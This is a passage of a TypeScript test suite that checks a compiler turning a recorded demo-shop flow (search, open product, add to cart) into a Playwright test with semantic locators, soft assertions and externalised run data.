import { execFile } from "node:child_process";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { createRequire } from "node:module";
import os from "node:os";
import path from "node:path";
import { promisify } from "node:util";
import {
  GeneratedTestSchema,
  type AcceptanceCriterion,
  type ElementRef,
  type ExpectedOutcome,
  type ExplorationStep,
  type FactValue,
  type LocatorCandidate,
  type NormalizedRequirement,
  type ObservedFact,
  type PlannedStep,
  type ProvisionalResult,
  type TestDataValue,
  type TestPlan,
} from "@platform/contracts";
import ts from "typescript";
import { describe, expect, it } from "vitest";
import type { StageContext } from "../orchestrator/stages";
import { checkGeneratedSource } from "./ast-guard";
import { createGenerateTestStage, type GeneratedTestStore } from "./generate-stage";
import { HELPER_EXPORTS, HELPERS_SOURCE } from "./helpers-template";
import { compilePlaywrightTest, type CompileTestInput } from "./test-compiler";

// ---------------------------------------------------------------------------------------------
// Fixture: the demo-shop flow as the executor records it
//   Navigate / → Click link Products → Fill Search with iPhone → Click iPhone 17 Pro →
//   [checkpoint before_add] → Click Add to cart → [checkpoint after_add]
// ---------------------------------------------------------------------------------------------

const TARGET = "https://shop.example.com/";
const XPATH = "/html[1]/body[1]/main[1]/a[3]";

const ref = (chosen: LocatorCandidate, extra: Partial<ElementRef> = {}): ElementRef => ({
  candidates: [chosen, { strategy: "xpath", selector: XPATH }],
  chosenIndex: 0,
  framePath: [],
  ...extra,
});
const byRole = (role: string, name: string) => ref({ strategy: "role", role, name, exact: true });
const byTestId = (value: string) => ref({ strategy: "testId", value });

type StepDraft = Partial<ExplorationStep> & Pick<ExplorationStep, "kind">;
const flow = (...drafts: StepDraft[]): ExplorationStep[] =>
  drafts.map((d, index) => ({
    id: d.kind === "checkpoint" ? `st_cp_${index}` : `st_${index}`,
    runId: "run_1",
    index,
    plannedStepId: null,
    instruction: `${d.kind} step`,
    element: null,
    inputRef: null,
    onGoldenPath: true,
    urlBefore: TARGET,
    urlAfter: TARGET,
    outcome: "SUCCESS",
    blockReason: null,
    error: null,
    startedAt: "2026-09-26T10:00:00.000Z",
    durationMs: 5,
    artifactIds: [],
    llm: null,
    ...d,
  }));

const shopFlow = (over: { productName?: string; fill?: Partial<ExplorationStep> } = {}) =>
  flow(
    { kind: "navigate", plannedStepId: "PS-1", instruction: `Navigate to ${TARGET}` },
    { kind: "observe", plannedStepId: "PS-2", onGoldenPath: false },
    { kind: "act", plannedStepId: "PS-2", element: byRole("link", "Products") },
    { kind: "fill", plannedStepId: "PS-3", element: byRole("searchbox", "Search"), inputRef: { source: "literal", key: "iPhone" }, ...over.fill },
    { kind: "act", plannedStepId: "PS-4", element: byRole("link", over.productName ?? "iPhone 17 Pro") },
    { kind: "checkpoint", plannedStepId: "PS-5" }, // index 5 → st_cp_5
    { kind: "act", plannedStepId: "PS-6", element: byRole("button", "Add to cart") },
    { kind: "checkpoint", plannedStepId: "PS-7" }, // index 7 → st_cp_7
  );
const BEFORE = "st_cp_5";
const AFTER = "st_cp_7";

const planned = (id: string, kind: PlannedStep["kind"], extra: Partial<PlannedStep> = {}): PlannedStep => ({
  id,
  kind,
  description: `${kind} ${id}`,
  criterionIds: [],
  destructive: false,
  ...extra,
});
const plan: TestPlan = {
  runId: "run_1",
  requirementRevision: 1,
  scenarios: [
    {
      id: "SC-1",
      title: "Add a product to the cart",
      criterionIds: ["AC-1"],
      steps: [
        planned("PS-1", "navigate"),
        planned("PS-2", "click"),
        planned("PS-3", "search", { inputRef: { source: "literal", key: "iPhone" } }),
        planned("PS-4", "click"),
        planned("PS-5", "capture_checkpoint", { checkpoint: "before_add" }),
        planned("PS-6", "click"),
        planned("PS-7", "capture_checkpoint", { checkpoint: "after_add" }),
      ],
    },
  ],
  blockedCriteria: [],
  stopConditions: [],
};

type Mode = NonNullable<ObservedFact["read"]>["mode"];
const fact = (key: string, stepId: string, value: FactValue, mode: Mode, element: ElementRef, provenance: ObservedFact["provenance"] = "DOM_VERIFIED"): ObservedFact => ({
  key,
  checkpoint: stepId === BEFORE ? "before_add" : "after_add",
  value,
  provenance,
  read: { element, mode },
  stepId,
});
const urlFact = (stepId: string): ObservedFact => ({
  key: "url",
  checkpoint: stepId === BEFORE ? "before_add" : "after_add",
  value: `${TARGET}products/iphone-17-pro`,
  provenance: "DOM_VERIFIED",
  read: null,
  stepId,
});
const shopFacts = (): ObservedFact[] => [
  urlFact(BEFORE),
  fact("cartCount", BEFORE, 0, "number", byTestId("cart-count")),
  urlFact(AFTER),
  fact("cartCount", AFTER, 1, "number", byTestId("cart-count")),
  fact("toast", AFTER, true, "visible", byTestId("toast")),
  fact("message", AFTER, "Added to cart", "text", byRole("status", "Cart status")),
  fact("miniCart", AFTER, ["iPhone 17 Pro"], "text_list", byTestId("mini-cart")),
];

const before = { key: "cartCount", checkpoint: "before_add" };
const after = { key: "cartCount", checkpoint: "after_add" };
const criterion = (id: string, expectedOutcome: ExpectedOutcome, statement = `Statement of ${id}`): AcceptanceCriterion => ({
  id,
  sourceText: "x",
  statement,
  expectedOutcome,
  preconditions: [],
  critical: true,
  ambiguity: null,
});
const shopCriteria = (): AcceptanceCriterion[] => [
  criterion("AC-1", { kind: "numeric_compare", left: after, operator: "gt", right: before }, "The cart count increases after adding a product"),
  criterion("AC-2", { kind: "visible", fact: { key: "toast", checkpoint: "after_add" }, expected: true }),
  criterion("AC-3", { kind: "text_matches", fact: { key: "message", checkpoint: "after_add" }, match: { mode: "contains", value: "added", caseSensitive: false } }),
  criterion("AC-4", { kind: "collection_contains", collection: { key: "miniCart", checkpoint: "after_add" }, item: "iPhone 17 Pro", match: "contains" }),
  criterion("AC-5", { kind: "semantic", description: "The product page looks trustworthy" }),
];
const requirementOf = (criteria: AcceptanceCriterion[]): NormalizedRequirement => ({
  runId: "run_1",
  revision: 1,
  originalText: "x",
  criteria,
  facts: [],
  confirmedAt: "2026-09-26T10:00:00.000Z",
});
const provisionalOf = (criteria: AcceptanceCriterion[], statuses: Record<string, ProvisionalResult["status"]> = {}): ProvisionalResult[] =>
  criteria.map((c) => {
    const status = statuses[c.id] ?? (c.expectedOutcome.kind === "semantic" ? "INCONCLUSIVE" : "PASS");
    return {
      criterionId: c.id,
      status,
      reason: status === "BLOCKED" ? "MISSING_SECRET" : status === "INCONCLUSIVE" ? (c.expectedOutcome.kind === "semantic" ? "AI_JUDGED_ONLY" : "FACT_NOT_OBSERVED") : null,
      factRefs: [],
      expected: "x",
      actual: null,
    };
  });

function input(over: Partial<CompileTestInput> & { statuses?: Record<string, ProvisionalResult["status"]> } = {}): CompileTestInput {
  const { statuses, ...rest } = over;
  const criteria = rest.requirement?.criteria ?? shopCriteria();
  return {
    requirement: requirementOf(criteria),
    plan,
    steps: shopFlow(),
    facts: shopFacts(),
    provisional: provisionalOf(criteria, statuses),
    targetUrl: TARGET,
    secretNames: [],
    testData: {},
    ...rest,
  };
}
const compile = (over: Parameters<typeof input>[0] = {}) => compilePlaywrightTest(input(over));

/** The source of one criterion's `test.step` block (from its title line to its closing line). */
function stepBlock(source: string, id: string): string {
  const start = source.indexOf(`await test.step(${JSON.stringify(`[${id}] `)} + data.criteria[${JSON.stringify(id)}].statement, async () => {`);
  if (start < 0) return "";
  const end = source.indexOf("\n  });", start);
  return source.slice(start, end + "\n  });".length);
}

/** Module specifiers of every import declaration. */
function importsOf(source: string): string[] {
  const file = ts.createSourceFile("run.spec.ts", source, ts.ScriptTarget.ES2022, true, ts.ScriptKind.TS);
  return file.statements.filter(ts.isImportDeclaration).map((d) => (d.moduleSpecifier as ts.StringLiteral).text);
}

const dataOf = (dataJson: string) => JSON.parse(dataJson) as { targetUrl: string; locators: Record<string, Record<string, string>>; items: Record<string, string>; inputs: Record<string, string>; urls: Record<string, string>; criteria: Record<string, Record<string, unknown>> };

// ---------------------------------------------------------------------------------------------
// Step 1: the discovered flow as a Playwright test
// ---------------------------------------------------------------------------------------------

describe("compilePlaywrightTest: the discovered flow (snapshot)", () => {
  it('waits for the observed SPA destination before checking the destination page', () => {
    const destination = TARGET + 'register';
    const steps = shopFlow().map(s => s.kind === 'act' && s.plannedStepId === 'PS-4' ? { ...s, urlAfter: destination } : s);
    const out = compile({ steps });
    expect(out.source).toMatch(/await page\.waitForURL\(data\.urls\.url\d+, \{ timeout: 30000 \}\)\.catch\(\(\) => \{\}\);/);
    expect(out.source.indexOf('waitForURL')).toBeLessThan(out.source.indexOf('// Checkpoint 1'));
    expect(Object.values(dataOf(out.dataJson).urls)).toContain(destination);
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it.each([
    ['scroll_into_view', 'scrollIntoViewIfNeeded'], ['hover', 'hover'], ['double_click', 'dblclick'],
  ] as const)('replays %s with %s, without changing it to a click', (actMethod, method) => {
    const steps = shopFlow().map(s => s.kind === 'act' ? { ...s, actMethod } : s);
    const out = compile({ steps });
    expect(out.source).toContain(`.${method}();`);
    expect(out.source).not.toContain('.click();');
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("compiles arrival-refined sections in the executed golden path (KI-089, 2026-11-22)", () => {
    const scenario = plan.scenarios[0]!;
    const sections = ["Shipping Address Continue", "Payment Information Continue"];
    const added = sections.map((description, i) => planned(`PS-${90 + i}`, "click", { description }));
    const revised = { ...plan, scenarios: [{ ...scenario, steps: [...scenario.steps.slice(0, 6), ...added, ...scenario.steps.slice(6)] }] };
    const original = shopFlow();
    const steps = [...original.slice(0, 6), ...flow(...sections.map((name, i) => ({ kind: "act" as const, plannedStepId: `PS-${90 + i}`, element: byRole("button", name) }))), ...original.slice(6)].map((s, index) => ({ ...s, index, id: s.plannedStepId?.startsWith("PS-9") ? `st_refined_${index}` : s.id }));
    const out = compile({ plan: revised, steps });
    const names = Object.values(dataOf(out.dataJson).locators).map((l) => l.name);
    expect(names).toEqual(expect.arrayContaining(sections));
    expect([...out.source.matchAll(/\.click\(/g)]).toHaveLength(5);
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("replays the golden path with semantic locators; every value comes from run-data.json", () => {
    const out = compile();
    expect(out.source).toMatchSnapshot();
    expect(GeneratedTestSchema.omit({ id: true }).parse(out)).toEqual(out);

    expect(importsOf(out.source).sort()).toEqual(["./helpers", "./run-data.json", "@playwright/test"]);
    expect(out.source).toContain('await page.goto(data.targetUrl, { waitUntil: "domcontentloaded" });');
    const data = dataOf(out.dataJson);
    expect(data.targetUrl).toBe(TARGET);

    // Replay order: the golden steps, in index order (the observe is not replayed).
    const actions = [...out.source.matchAll(/await (page\.goto|.*\.(click|fill))\(/g)].map((m) => m[2] ?? "goto");
    expect(actions).toEqual(["goto", "click", "fill", "click", "click"]);
    expect(out.source).toContain('page.getByRole("link", { name: data.locators.');
    expect(out.source).not.toMatch(/xpath=|css=/);

    // "iPhone" is read from data, never written into the source.
    expect(out.source).not.toContain("iPhone");
    expect(out.source).toMatch(/\.fill\(data\.inputs\.input1\);/);
    expect(data.inputs.input1).toBe("iPhone");
    expect(Object.values(data.locators).map((l) => l.name ?? l.value)).toEqual(
      expect.arrayContaining(["Products", "Search", "iPhone 17 Pro", "Add to cart", "cart-count"]),
    );

    expect(out.compiledCriteria).toEqual(["AC-1", "AC-2", "AC-3", "AC-4"]);
    expect(out.notCompiled).toEqual([{ criterionId: "AC-5", reason: expect.stringMatching(/semantic/i) }]);
    expect(out.helpersSource).toBe(HELPERS_SOURCE);
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("a select step (recorded as fill) replays as selectOption; test data values go to run-data.json as strings", () => {
    const steps = shopFlow({ fill: { plannedStepId: "PS-8", element: byRole("combobox", "Size"), inputRef: { source: "testData", key: "size" } } });
    const selectPlan = { ...plan, scenarios: [{ ...plan.scenarios[0]!, steps: [...plan.scenarios[0]!.steps, planned("PS-8", "select", { inputRef: { source: "testData", key: "size" } })] }] };
    const out = compile({ steps, plan: selectPlan, testData: { size: 42 } });
    expect(out.source).toMatch(/page\.getByRole\("combobox", \{ name: data\.locators\.loc\d+\.name, exact: true \}\)\.selectOption\(data\.inputs\.input1\);/);
    expect(dataOf(out.dataJson).inputs.input1).toBe("42");
  });

  it("a custom dropdown's choice (fillMethod choose, KI-097) replays with the helpers' chooseOption", () => {
    const steps = shopFlow({ fill: { plannedStepId: "PS-8", element: byRole("combobox", "Month"), inputRef: { source: "literal", key: "December" }, fillMethod: "choose" } });
    const selectPlan = { ...plan, scenarios: [{ ...plan.scenarios[0]!, steps: [...plan.scenarios[0]!.steps, planned("PS-8", "select", { inputRef: { source: "literal", key: "December" } })] }] };
    const out = compile({ steps, plan: selectPlan, testData: {} });
    expect(out.source).toMatch(/await chooseOption\(page\.getByRole\("combobox", \{ name: data\.locators\.loc\d+\.name, exact: true \}\), data\.inputs\.input1\);/);
    expect(out.source).toMatch(/import \{[^}]*\bchooseOption\b[^}]*\} from "\.\/helpers";/);
    expect(out.source).not.toContain("selectOption");
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it.each([
    ["select", { inputRef: { source: "testData", key: "country" }, generatedValue: "de" }, /\.selectOption\(data\.inputs\.input1\);/],
    ["check", { inputRef: { source: "literal", key: "on" } }, /getByRole\("combobox", \{ name: data\.locators\.loc\d+\.name, exact: true \}\)\.check\(\);/],
    ["fill", { inputRef: { source: "testData", key: "first_name" }, generatedValue: "Alex" }, /\.fill\(data\.inputs\.input1\);/],
  ] as const)("a required field the executor filled itself (KI-062) replays by its fillMethod %s, whatever its planned step's kind", (fillMethod, over, expected) => {
    const steps = shopFlow({ fill: { element: byRole("combobox", "Field"), fillMethod, ...over } });
    const out = compile({ steps, testData: {} });
    expect(out.compiledCriteria.length).toBeGreaterThan(0);
    expect(out.source).toMatch(expected);
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("every page.goto waits, like the executor's navigation, for a quiet network (bounded, best effort)", () => {
    const steps = flow(
      { kind: "navigate", plannedStepId: "PS-1", instruction: `Navigate to ${TARGET}` },
      { kind: "navigate", plannedStepId: "PS-2", instruction: `Navigate to ${TARGET}cart`, urlAfter: `${TARGET}cart` },
      { kind: "checkpoint", plannedStepId: "PS-3" },
    );
    const facts = [fact("cartCount", "st_cp_2", 1, "number", byTestId("cart-count"))];
    const out = compile({ steps, facts, requirement: requirementOf([criterion("AC-1", { kind: "numeric_compare", left: after, operator: "eq", right: 1 })]) });
    const quiet = 'await page.waitForLoadState("networkidle", { timeout: 3000 }).catch(() => {});';
    expect(out.source).toContain(`await page.goto(data.targetUrl, { waitUntil: "domcontentloaded" });\n  ${quiet}\n  await page.goto(data.urls.url1, { waitUntil: "domcontentloaded" });\n  ${quiet}\n`);
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("a later navigate step replays as page.goto to its URL from run-data.json", () => {
    const steps = flow(
      { kind: "navigate", plannedStepId: "PS-1", instruction: `Navigate to ${TARGET}` },
      { kind: "navigate", plannedStepId: "PS-2", instruction: `Navigate to ${TARGET}cart`, urlAfter: `${TARGET}cart` },
      { kind: "checkpoint", plannedStepId: "PS-3" },
    );
    const facts = [fact("cartCount", "st_cp_2", 1, "number", byTestId("cart-count"))];
    const out = compile({
      steps,
      facts,
      requirement: requirementOf([criterion("AC-1", { kind: "numeric_compare", left: after, operator: "eq", right: 1 })]),
    });
    expect(out.source).toMatch(/await page\.goto\(data\.targetUrl, \{ waitUntil: "domcontentloaded" \}\);\n.*\n {2}await page\.goto\(data\.urls\.url1, \{ waitUntil: "domcontentloaded" \}\);/);
    expect(dataOf(out.dataJson).urls.url1).toBe(`${TARGET}cart`);
    expect(out.source).toContain('.toBeCloseTo(data.criteria["AC-1"].right, 9)');
  });

  it("waits for a click's background requests before replaying the next step (KI-049)", () => {
    const out = compile();
    const clicks = out.source.split("\n").filter((line) => line.endsWith(".click();"));
    expect(clicks.length).toBeGreaterThan(0);
    for (const [index, click] of clicks.entries()) {
      expect(out.source).toContain(`const action${index + 1} = trackActionRequests(page);\n${click}\n  await action${index + 1}();`);
    }
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("a search submitted with Enter in its field replays as press(\"Enter\"), accepted by the guard (R1)", () => {
    const steps = shopFlow().map((s) =>
      s.plannedStepId === "PS-4" && s.kind === "act" ? { ...s, element: byRole("searchbox", "Search"), actMethod: "press_enter" as const } : s,
    );
    const out = compile({ steps });
    expect(out.source).toMatch(/getByRole\("searchbox", \{ name: [^}]+\}\)\.press\("Enter"\);/);
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("replays nothing after the last checkpoint a compiled criterion needs", () => {
    const steps = [...shopFlow(), ...flow({ kind: "act", element: byRole("link", "Checkout") }).map((s) => ({ ...s, index: 8, id: "st_8" }))];
    const out = compile({ steps });
    expect(JSON.stringify(dataOf(out.dataJson).locators)).not.toContain("Checkout");
    expect(out.source.trimEnd().endsWith("});")).toBe(true);
  });
});

// ---------------------------------------------------------------------------------------------
// Step 2: locator priority
// ---------------------------------------------------------------------------------------------

describe("compilePlaywrightTest: locators", () => {
  const withAddToCart = (element: ElementRef) =>
    compile({ steps: shopFlow().map((s) => (s.plannedStepId === "PS-6" ? { ...s, element } : s)) });
  const lineOf = (source: string, suffix: string) => source.split("\n").find((l) => l.endsWith(suffix)) ?? "";

  it("role + name → page.getByRole(role, { name }), never CSS/XPath", () => {
    const out = withAddToCart(byRole("button", "Add to cart"));
    const line = out.source.split("\n").find((l) => l.includes('getByRole("button"'))!;
    expect(line).toMatch(/^  await page\.getByRole\("button", \{ name: data\.locators\.(loc\d+)\.name, exact: true \}\)\.click\(\);$/);
    const key = /data\.locators\.(loc\d+)/.exec(line)![1]!;
    expect(dataOf(out.dataJson).locators[key]).toEqual({ name: "Add to cart" });
    expect(out.notes).toEqual([]);
  });

  it("an element located only by XPath → XPath locator, a // brittle-locator comment and a note", () => {
    const out = withAddToCart({ candidates: [{ strategy: "xpath", selector: "/html[1]/body[1]/div[2]/button[1]" }], chosenIndex: 0, framePath: [] });
    const lines = out.source.split("\n");
    const at = lines.findIndex((l) => /page\.locator\(data\.locators\.loc\d+\.selector\)\.click\(\);$/.test(l));
    expect(at).toBeGreaterThan(0);
    expect(lines[at - 1]!.trim()).toBe("// brittle-locator");
    const key = /data\.locators\.(loc\d+)/.exec(lines[at]!)![1]!;
    expect(dataOf(out.dataJson).locators[key]).toEqual({ selector: "xpath=/html[1]/body[1]/div[2]/button[1]" });
    expect(out.notes).toEqual([expect.stringMatching(/step 6 .*XPath.*brittle-locator/i)]);
  });

  it("uses the recorded (chosen) candidate, like the recorder's resolveElement", () => {
    const out = withAddToCart({
      candidates: [{ strategy: "role", role: "button", name: "Add to cart", exact: true }, { strategy: "text", text: "Add to cart", exact: true }],
      chosenIndex: 1,
      framePath: [],
    });
    expect(lineOf(out.source, ".click();")).toBeTruthy();
    expect(out.source).toMatch(/await page\.getByText\(data\.locators\.loc\d+\.text, \{ exact: true \}\)\.click\(\);/);
    expect(out.source).not.toContain('getByRole("button"');
  });

  it.each<[LocatorCandidate, RegExp, Record<string, string>]>([
    [{ strategy: "label", text: "Email" }, /page\.getByLabel\(data\.locators\.loc\d+\.text, \{ exact: true \}\)\.click\(\);/, { text: "Email" }],
    [{ strategy: "placeholder", text: "Search products" }, /page\.getByPlaceholder\(data\.locators\.loc\d+\.text, \{ exact: true \}\)\.click\(\);/, { text: "Search products" }],
    [{ strategy: "text", text: "Buy", exact: false }, /page\.getByText\(data\.locators\.loc\d+\.text, \{ exact: false \}\)\.click\(\);/, { text: "Buy" }],
    [{ strategy: "testId", value: "buy" }, /page\.getByTestId\(data\.locators\.loc\d+\.value\)\.click\(\);/, { value: "buy" }],
    [{ strategy: "css", selector: "#add" }, /page\.locator\(data\.locators\.loc\d+\.selector\)\.click\(\);/, { selector: "css=#add" }],
  ])("%j → the same Playwright locator the recorder resolved", (candidate, pattern, stored) => {
    const out = withAddToCart({ candidates: [candidate], chosenIndex: 0, framePath: [] });
    expect(out.source).toMatch(pattern);
    expect(Object.values(dataOf(out.dataJson).locators)).toContainEqual(stored);
  });

  it("an element the recorder could not replay (not in the main frame) → the flow is not replayable, nothing compiles", () => {
    const out = withAddToCart({ ...byRole("button", "Add to cart"), framePath: ["iframe#shop"] });
    expect(out.compiledCriteria).toEqual([]);
    for (const id of ["AC-1", "AC-2", "AC-3", "AC-4"]) {
      expect(out.notCompiled).toContainEqual({ criterionId: id, reason: expect.stringMatching(/cannot be replayed.*step 6/i) });
    }
  });
});

// ---------------------------------------------------------------------------------------------
// Step 3: assertion policy
// ---------------------------------------------------------------------------------------------

describe("compilePlaywrightTest: assertions", () => {
  it("each compiled criterion's assertions sit inside test.step('[AC-n] <statement>'), soft, with an '[AC-n] …' message", () => {
    const out = compile();
    const data = dataOf(out.dataJson);
    for (const id of out.compiledCriteria) {
      const block = stepBlock(out.source, id);
      expect(block, id).not.toBe("");
      expect(block).toContain(`const message = "[${id}] " + data.criteria["${id}"].statement;`);
      const assertions = block.split("\n").filter((l) => /expect/i.test(l));
      expect(assertions.length).toBeGreaterThan(0);
      for (const a of assertions) expect(a).toMatch(/expect\.soft\(.*, message\)|softExpect\.poll\(.*\{ message \}\)/);
    }
    expect(data.criteria["AC-1"]!.statement).toBe("The cart count increases after adding a product");
    // Outside the steps: no assertion; navigation and actions stay hard (plain awaits).
    const outside = out.compiledCriteria.reduce((s, id) => s.replace(stepBlock(s, id), ""), out.source);
    expect(outside).not.toMatch(/expect(\.soft)?\(|softExpect\.poll/);
    expect(outside).toContain("const softExpect = expect.configure({ soft: true });");
  });

  it("each criterion's step sits at the latest checkpoint it references; earlier facts are read into variables at their own checkpoint", () => {
    const out = compile();
    const src = out.source;
    const readBefore = src.indexOf("const fact1 = await readNumberOrZero(page.getByTestId(data.locators.");
    const addToCart = src.search(/getByRole\("button", \{ name: data\.locators\.loc\d+\.name, exact: true \}\)\.click\(\)/);
    const ac1 = src.indexOf(stepBlock(src, "AC-1"));
    expect(readBefore).toBeGreaterThan(0);
    expect(readBefore).toBeLessThan(addToCart);
    expect(addToCart).toBeLessThan(ac1);
    // The "after" value is polled (the badge may update after the click), compared with the saved "before".
    expect(stepBlock(src, "AC-1")).toContain("expect.soft(fact1, message).not.toBeNull();");
    expect(stepBlock(src, "AC-1")).toMatch(
      /await softExpect\.poll\(\(\) => readNumberOrZero\(page\.getByTestId\(data\.locators\.loc\d+\.value\), 0\), \{ message \}\)\.toBeGreaterThan\(fact1 \?\? Number\.NaN\);/,
    );
  });

  it("every fact at the criterion's own checkpoint is re-read inside the poll (none is read once before the step)", () => {
    const facts = [...shopFacts(), fact("subtotal", AFTER, 1299, "number", byTestId("subtotal"))];
    const subtotal = { key: "subtotal", checkpoint: "after_add" };
    const out = compile({
      facts,
      requirement: requirementOf([
        criterion("AC-1", { kind: "numeric_compare", left: subtotal, operator: "gte", right: after }),
        criterion("AC-2", { kind: "collection_contains", collection: { key: "miniCart", checkpoint: "after_add" }, item: { key: "message", checkpoint: "after_add" }, match: "equals" }),
      ]),
    });
    expect(out.compiledCriteria).toEqual(["AC-1", "AC-2"]);
    expect(out.source).not.toContain("const fact");
    expect(out.source).not.toContain("not.toBeNull");
    expect(stepBlock(out.source, "AC-1")).toMatch(
      /await softExpect\.poll\(async \(\) => difference\(await readNumber\(page\.getByTestId\(data\.locators\.loc\d+\.value\), 0\), await readNumberOrZero\(page\.getByTestId\(data\.locators\.loc\d+\.value\), 0\)\), \{ message \}\)\.toBeGreaterThanOrEqual\(0\);/,
    );
    expect(stepBlock(out.source, "AC-2")).toMatch(
      /await softExpect\.poll\(async \(\) => listContains\(await readTextList\(page\.getByTestId\(data\.locators\.loc\d+\.value\), 0\), await readText\(page\.getByRole\("status", \{ name: data\.locators\.loc\d+\.name, exact: true \}\), 0\), "equals"\), \{ message \}\)\.toBe\(true\);/,
    );
  });

  it("each checkpoint first waits (bounded, best effort) for the page's load state, like the executor's settle", () => {
    const lines = compile().source.split("\n");
    const checkpoints = lines.flatMap((l, i) => (l.trim().startsWith("// Checkpoint") ? [i] : []));
    expect(checkpoints).toHaveLength(2);
    for (const i of checkpoints) expect(lines[i + 1]!.trim()).toBe('await page.waitForLoadState("load", { timeout: 10000 }).catch(() => {});');
  });

  it("visible → web-first toBeVisible / toBeHidden", () => {
    const out = compile();
    expect(stepBlock(out.source, "AC-2")).toMatch(/await expect\.soft\(page\.getByTestId\(data\.locators\.loc\d+\.value\), message\)\.toBeVisible\(\);/);
    const hidden = compile({ requirement: requirementOf([criterion("AC-2", { kind: "visible", fact: { key: "toast", checkpoint: "after_add" }, expected: false })]) });
    expect(stepBlock(hidden.source, "AC-2")).toMatch(/\.toBeHidden\(\);/);
  });

  it("replays a generated order number without requiring the number from exploration", () => {
    const facts = shopFacts().map((f) => f.key === "toast" ? { ...f, read: { mode: "visible" as const,
      element: ref({ strategy: "text", text: "Order number: 12456", exact: true }) } } : f);
    const check = criterion("AC-2", { kind: "visible", fact: { key: "toast", checkpoint: "after_add" }, expected: true });
    const result = compile({ facts, requirement: requirementOf([{ ...check, statement: "The site shows a generated order number on the order confirmation." }]) });
    expect(stepBlock(result.source, "AC-2")).toContain('page.getByText(new RegExp(data.criteria["AC-2"].pattern, "i"))');
    expect(result.dataJson).not.toContain("12456");
    const locator = new RegExp(String(dataOf(result.dataJson).criteria["AC-2"]!.pattern), "i");
    expect(locator.test("Order number: 78910")).toBe(true);
    expect(locator.test("Order number: pending")).toBe(false);
    expect(checkGeneratedSource(result.source)).toEqual([]);
    const exact = compile({ facts, requirement: requirementOf([{ ...check, statement: "Order number 12456 is visible." }]) });
    expect(exact.dataJson).toContain("12456");
  });

  it('replays a grounded absent field with the same label matching semantics', () => {
    const absent = shopFacts().map(f => f.key === 'toast' ? { ...f, value: false, read: { element: ref({ strategy: 'label', text: 'Company', exact: false }), mode: 'visible' as const } } : f);
    const out = compile({ facts: absent, requirement: requirementOf([criterion('AC-2', { kind: 'visible', fact: { key: 'toast', checkpoint: 'after_add' }, expected: false })]) });
    expect(stepBlock(out.source, 'AC-2')).toMatch(/getByLabel\(data\.locators\.loc\d+\.text, \{ exact: false \}\).*toBeHidden/);
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it.each(['text', 'value'] as const)('replays %s field reads as input values, not empty text content', mode => {
    const facts = shopFacts().map(f => f.key === 'message' ? { ...f, value: 'Tester', read: { element: byRole('textbox', 'Last name *'), mode } } : f);
    const requirement = requirementOf([criterion('AC-3', { kind: 'text_matches', fact: { key: 'message', checkpoint: 'after_add' }, match: { mode: 'equals', value: 'Tester', caseSensitive: true } })]);
    const out = compile({ facts, requirement });
    const block = stepBlock(out.source, 'AC-3');
    expect(block).toContain('softExpect.poll(');
    expect(block).toContain('readText(');
    expect(block).not.toContain('toHaveText(');
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("text_matches → toHaveText / toContainText (case per criterion); regex and URL facts are polled with the verifier's normalization", () => {
    const textCriterion = (match: { mode: "equals" | "contains" | "regex"; value: string; caseSensitive: boolean }, key = "message") =>
      requirementOf([criterion("AC-3", { kind: "text_matches", fact: { key, checkpoint: "after_add" }, match })]);
    const contains = compile();
    expect(stepBlock(contains.source, "AC-3")).toMatch(
      /await expect\.soft\(page\.getByRole\("status", \{ name: data\.locators\.loc\d+\.name, exact: true \}\), message\)\.toContainText\(data\.criteria\["AC-3"\]\.value, \{ ignoreCase: true, useInnerText: true \}\);/,
    );
    expect(dataOf(contains.dataJson).criteria["AC-3"]).toEqual({ statement: "Statement of AC-3", value: "added" });

    const equals = compile({ requirement: textCriterion({ mode: "equals", value: "Added to cart", caseSensitive: true }) });
    expect(stepBlock(equals.source, "AC-3")).toMatch(/\.toHaveText\(data\.criteria\["AC-3"\]\.value, \{ ignoreCase: false, useInnerText: true \}\);/);

    const regex = compile({ requirement: textCriterion({ mode: "regex", value: "^Added\\b", caseSensitive: false }) });
    expect(stepBlock(regex.source, "AC-3")).toMatch(
      /await softExpect\.poll\(async \(\) => collapseText\(await readText\(page\.getByRole\("status", .*\), 0\)\), \{ message \}\)\.toMatch\(new RegExp\(data\.criteria\["AC-3"\]\.pattern, "i"\)\);/,
    );
    expect(dataOf(regex.dataJson).criteria["AC-3"]!.pattern).toBe("^Added\\b");

    const url = compile({ requirement: textCriterion({ mode: "contains", value: "/products/", caseSensitive: false }, "url") });
    expect(stepBlock(url.source, "AC-3")).toContain(
      'await softExpect.poll(() => foldText(page.url()), { message }).toContain(foldText(data.criteria["AC-3"].value));',
    );
  });

  it("numeric_delta → the polled difference is close to the expected delta; counters read as the verifier reads them (KI-060)", () => {
    const out = compile({ requirement: requirementOf([criterion("AC-1", { kind: "numeric_delta", before, after, delta: 1 })]) });
    expect(stepBlock(out.source, "AC-1")).toMatch(
      /await softExpect\.poll\(async \(\) => difference\(await readNumberOrZero\(page\.getByTestId\(data\.locators\.loc\d+\.value\), 0\), fact1\), \{ message \}\)\.toBeCloseTo\(data\.criteria\["AC-1"\]\.delta, 9\);/,
    );
    expect(out.source).toMatch(/const fact1 = await readNumberOrZero\(page\.getByTestId\(data\.locators\.loc\d+\.value\)\);/);
    expect(dataOf(out.dataJson).criteria["AC-1"]!.delta).toBe(1);
  });

  it("numeric_compare against a later fact flips the operator so the later (polled) value is on the left", () => {
    const out = compile({ requirement: requirementOf([criterion("AC-1", { kind: "numeric_compare", left: before, operator: "lt", right: after })]) });
    expect(stepBlock(out.source, "AC-1")).toMatch(/\.poll\(\(\) => readNumberOrZero\(.*\), \{ message \}\)\.toBeGreaterThan\(fact1 \?\? Number\.NaN\);/);
  });

  it("numeric_compare replays empty cart quantities as zero, but keeps non-counter numbers nullable", () => {
    for (const key of ["cartQuantity", "price"]) {
